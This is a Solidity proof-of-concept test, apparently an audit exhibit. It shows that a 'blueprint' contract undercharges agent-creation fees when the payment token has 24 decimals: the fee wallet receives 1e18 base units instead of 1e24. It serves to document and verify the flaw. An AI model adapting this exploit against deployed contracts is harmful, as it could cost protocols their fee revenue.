// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract HighDecimalsToken_9113_L07_r1 is MockERC20 {
    function decimals() public pure returns (uint8) {
        return 24;
    }
}

contract Exploit_9113_L07_r1 is ExhibitHarness {
    HighDecimalsToken_9113_L07_r1 internal token;
    address internal user = address(0xBEEF);
    address internal feeWallet;
    bytes32 internal pid = bytes32(uint256(0x1234));

    function exploit() internal override {
        feeWallet = blueprint.feeCollectionWalletAddress();
        token = new HighDecimalsToken_9113_L07_r1();

        _victim(feeWallet);
        _attacker(user);
        _protocol(address(blueprint));
        _measureToken(address(token));

        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setup();
        _attack();

        uint256 intended = 1e18 * 10 ** (24 - 18); // 1e24 base units for a 24-decimal token
        assertEq(token.balanceOf(feeWallet), 1e18, "undercharge not observed");
        assertLt(token.balanceOf(feeWallet), intended, "fee should be undercharged vs 24-dec");
        assertEq(token.balanceOf(user), 1e30 - 1e18, "victim charged wrong base units");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 1e18);

        token.mint(user, 1e30);
        vm.prank(user);
        token.approve(address(blueprint), type(uint256).max);
    }

    function _attack() private {
        vm.prank(user);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(token));
    }
}
